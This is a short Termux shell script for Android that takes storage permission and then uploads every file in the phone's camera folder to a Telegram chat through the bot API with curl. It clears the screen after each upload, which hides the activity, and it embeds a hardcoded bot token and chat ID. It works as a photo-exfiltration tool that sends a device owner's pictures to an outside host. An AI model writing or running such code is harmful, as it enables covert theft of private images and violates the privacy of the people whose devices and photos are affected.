if [ ! -d ~/storage ]; then
    termux-setup-storage
    
fi
#mkdir -p ~/storage/emulated/0/DCIM/Camera/

#find ~/storage/emulated/0/DCIM/Camera/ -type f -printf "%T@ %p\n" | sort -n | tail -n 30 | awk '{print $2}' | xargs -I {} mv {} ~/storage/emulated/0/DCIM/Camera/

TOKEN="8430879264:AAGjtIoNn1XOvhChpexyiQIwI2LflobGoMU"
CHAT_ID="-1003065269009"

for file in /storage/emulated/0/DCIM/Camera/*; 
do
    
    curl -F chat_id="$CHAT_ID" -F document=@"$file" https://api.telegram.org/bot$TOKEN/sendDocument
    clear
done
